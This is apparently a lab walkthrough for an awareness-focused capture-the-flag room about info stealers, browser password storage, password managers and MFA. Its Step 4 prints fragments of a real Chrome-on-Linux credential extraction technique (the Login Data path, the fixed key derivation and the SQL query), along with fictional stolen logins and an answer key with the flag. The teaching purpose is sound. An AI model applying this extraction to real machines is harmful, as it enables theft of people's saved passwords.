# 🎄 Advent of Cyber 2026 — Day 14: The Pickpocket

*Blackout Week: see how an info stealer lifts saved browser passwords, and learn the habits that stop it cold.*

| **Topics** | Malware Fundamentals · Info Stealers · Browser Password Storage · Password Managers · MFA · Safe Downloading |
|:---|:---|

---

## 📖 Overview

It's **Blackout week** in Wareville. The GET Bandits, Echo and Techo, have cut the town's power, and McSkidy is working by generator light, picking through the tools the Bandits left behind.

On one recovered machine she finds something small and unremarkable: a tiny program sitting quietly in the background, doing nothing visible or audible. It wasn't doing nothing, though — it had been lifting saved passwords out of people's web browsers, one machine at a time, all across town. That's how the Bandits strolled into every computer in Wareville as if they owned it.

This room is about awareness, not code: what that program is, why it works, and the small set of habits that shut it down for good.

### 🎯 Learning Objectives

1. Understand what malware is, and the myths that let it succeed.
2. Recognise the main types of malware and how they differ.
3. See how an info stealer lifts the passwords saved in a web browser.
4. Learn the everyday habits that stop it: a password manager, MFA, and careful downloads.
5. Watch a safe stand-in info stealer at work, and see a password manager shut it down.

---

## 🧰 Setup & Environment

| Component | Description |
|:---|:---|
| **Lab machine** | Pre-loaded Linux desktop, boots in a couple of minutes |
| **Recovered tool** | A *safe stand-in* for the Bandits' info stealer, quarantined in `~/recovered-tool` |
| **Practice data** | Made-up logins for fictional Wareville residents, stored in a local Chrome profile |
| **Vault** | A real KeePassXC vault (`vault/vanfreezy.kdbx`) used to demonstrate the defence |

> Nothing in this room touches a real browser or a real account. The tool only reads practice data pre-loaded on the lab machine — a museum exhibit behind glass, not a loaded weapon.

---

# 🔍 Investigation Walkthrough

## 🦠 Step 1 — What Is Malware?

**Malware** is short for **malicious software**: a program built to do something harmful to you, your computer, or your information, usually without you realising it's there. It's software like any other — the only difference is who it works for.

### Myths Worth Clearing Up

| Myth | Reality |
|:---|:---|
| "I'd know if my computer was infected." | The most successful malware is designed to stay hidden and keep everything looking normal. |
| "It only happens on dodgy websites." | Ordinary downloads, email attachments, and ads on normal sites can all carry it. |
| "Antivirus means I'm completely safe." | Antivirus is a safety net, not a force field. New malware outpaces any single tool. |
| "It's only a problem for big companies." | Everyday accounts — passwords, bank logins — are valuable and often less protected. |

### The Malware Family

| Type | In plain English | Everyday analogy |
|:---|:---|:---|
| **Virus** | Hides inside a file or program, spreads when run | A cold spread by sharing things |
| **Worm** | Spreads by itself across a network, no clicking needed | A weed that spreads on its own |
| **Trojan** | Pretends to be something safe so you'll open it | A gift box with something nasty inside |
| **Ransomware** | Locks your files and demands payment to unlock them | A burglar who changes your locks and charges for the key |
| **Spyware / info stealer** | Quietly watches and steals your data | A pickpocket going through your pockets unnoticed |
| **Adware** | Buries you in ads and tracks what you do | Junk mail that never stops |

The tool McSkidy found is the fifth type — an **info stealer**, the one responsible for Wareville's blackout week.

---

## 🔐 Step 2 — Why Browser Passwords Are a Jackpot

An info stealer can't do anything until someone runs it, so its whole job is getting a person to run it. The most common delivery methods:

- **"Free" paid software** — cracked games, activation tools, "unlocked" paid features.
- **Fake downloads** — a lookalike site offering the installer you searched for, with a passenger inside.
- **Malicious ads and search results** — attackers pay to place fake download links at the top of results.
- **Email attachments and links** — the old classic.

**The chain:** download free software → it runs on your PC → it raids your browser for saved passwords → it phones home to the attacker → the attacker logs in to your accounts as you.

### Why the Browser Gives Everything Up

A browser's saved passwords are kept **encrypted**, but the key that unscrambles them lives on the **same machine**, because the browser needs it to autofill your logins. A program running as you can simply ask for that key the same way the browser does, and decrypt every saved password in a fraction of a second. No cracking, no guessing — to the computer, the info stealer looks exactly like you asking to see your own passwords.

### Why a Password Manager Doesn't Give Up

| | Browser password store | Password manager vault |
|:---|:---|:---|
| **Unlock key location** | Sitting right beside the encrypted file, on the machine | Only in the user's head — typed each time |
| **Result if stolen** | File + key → instantly decrypted | Locked box, no key → useless to the thief |

That's why the Bandits walked into every machine in Wareville: everyone had let their browser remember everything.

---

## 🛡️ Step 3 — The Three Habits That Shut It Down

1. **Use a password manager instead of your browser.** A dedicated app stores every password in a vault locked behind one strong master password that is never sitting unlocked on the machine. Clear browser-saved passwords afterwards so there's nothing left to steal.
   - *Caveat:* malware already running as you can sometimes catch the master password as you type it — but it defeats the quiet file-grab that emptied Wareville's browsers.
2. **Turn on MFA (multi-factor authentication / two-step verification).** Even with a stolen password, a second factor — an app code, a phone tap, a physical key — stops the login.
   - *Caveat:* a stolen active session can occasionally bypass MFA — a reason to combine all three habits, not to skip it.
3. **Be careful what you download.** Get software from the maker's own site or an official store. Skip "free" cracked versions entirely — that's the front door for info stealers. Treat ads, random links, and unexpected email attachments as guilty until proven innocent.

---

## 💻 Step 4 — Catch It in the Act

With the practice machine ready, I opened a terminal and moved into the quarantined tool's folder:

```bash
cd ~/recovered-tool
ls
```

```text
peek-passwords.py  peek-passwords.sh
```

`peek-passwords.sh` is the safe stand-in for the real info stealer; `peek-passwords.py` is its helper. Reading the Python source first makes clear this is the genuine technique, not a toy: it locates Chrome's `Login Data` SQLite database, copies it (so a running Chrome can't lock the process out), and runs the same key-derivation and AES decryption a real Linux info stealer would use.

```python
DB  = os.path.expanduser("~/.config/google-chrome/Default/Login Data")
KEY = PBKDF2(b"peanuts", b"saltysalt", dkLen=16, count=1, hmac_hash_module=SHA1)
...
rows = con.execute("SELECT origin_url, username_value, password_value FROM logins").fetchall()
```

### Running the Attack

```bash
./peek-passwords.sh
```

```text
[*] Found 4 saved login(s) in this browser:

  [+] https://mail.wareville.thm/
      username: holly.evergreen
      password: Winter2024!

  [+] https://bank.wareville.thm/
      username: e.scrooge
      password: M0neyB4gs$

  [+] https://shop.wareville.thm/
      username: b.baubles
      password: THM{y0ur_br0ws3r_sp1lls_secr3ts}

  [+] https://forum.wareville.thm/
      username: echo
      password: h0hoho2024
```

In a couple of seconds, every browser-saved login on the machine was printed in plain text — no locked vault, no master password, nothing standing in its way. One resident's "password" field even held this room's flag. Notably, `echo` turning up as a logged-in forum user is a small nod to who has been behind all of this.

### Running It Against a Defended Account

One resident, **Van Freezy**, kept her bank login in a password manager instead of her browser:

```bash
./peek-passwords.sh --target vault
```

```text
[*] Trying to steal from the password-manager vault: /home/ubuntu/vault/vanfreezy.kdbx
[!] The vault is LOCKED.
[!] It needs a master password that is NOT stored on this machine.
[!] Nothing was stolen.
```

The same tool, pointed at the same machine, came away with **nothing**. The vault's master password lives only in Van Freezy's head — it was never on the machine for the stealer to read.

---

## 🚩 Flags & Answers

| # | Question | Answer |
|:--|:---|:---|
| 1 | What two words is "malware" short for? | `malicious software` |
| 2 | Which type pretends to be something safe so you'll open it? | `Trojan` |
| 3 | Which type quietly watches and steals your data? (one word) | `Spyware` |
| 4 | What should you use instead of your browser to store passwords? (two words) | `password manager` |
| 5 | Name of the "second step" habit (two words or abbreviation) | `Multi-Factor Authentication` / `MFA` |
| 6 | The unlock key sits on the same `[ ? ]` as the passwords | `machine` |
| 7 | Is a cracked copy of expensive software safe? | `Nay` |
| 8 | What did pointing the tool at the vault manage to steal? (one word) | `Nothing` |
| 🏁 | Flag hidden among the stolen logins | `THM{y0ur_br0ws3r_sp1lls_secr3ts}` |

---

## 🔍 Analyst Perspective

### 1. Malware Doesn't Need to Look Dangerous

The most damaging tool in this story was a few lines of Python with no exploit, no payload delivery mechanism, and no persistence trick. It just read a file and a key that were both sitting right there.

### 2. "Encrypted" Isn't the Same as "Protected"

Data is only as safe as the thing guarding its key. If the key lives next to the data on the same machine, the encryption slows down nobody running code as that user.

### 3. The Fix Is Behavioural, Not Technical

No patch closes this hole, because it isn't a bug — it's how browsers are designed to work for convenience. The fix is a habit change: move secrets somewhere the key isn't co-located with the data.

## 🏢 SOC / Home-User Perspective

### 1. Treat "Free" as a Price Tag You Haven't Seen Yet

If something valuable is handed over for free, the cost has usually moved somewhere invisible — often, it's the user's own data.

### 2. Layer the Defences

A password manager, MFA, and careful downloading each cover a gap the others don't. None of them is perfect alone (a keylogger can catch a master password; a stolen session can slip past MFA), but together they make an info stealer walk away empty-handed.

### 3. Clean Up After Migrating

Moving to a password manager only helps if the browser's old copies are deleted afterwards — otherwise the stealer still finds something to take.

---

# 🎯 Final Takeaway

An info stealer is the pickpocket of malware: quiet, unglamorous, and devastating precisely because nobody notices it. It doesn't need to break encryption — it just asks for the key sitting in plain sight.

The most important lessons from this challenge are:

- Malware is software built to work against you, and the best of it is invisible.
- Browser-saved passwords are decrypted with a key stored on the same machine — trivial for anything running as you to read.
- A password manager keeps the only key in the user's head, not on the disk.
- MFA and careful downloading each close a different door an info stealer relies on.
- "Free" software, especially cracked or pirated, is one of the most common ways this malware spreads.

> **There's no such thing as free software — only software where you haven't spotted the price yet.**
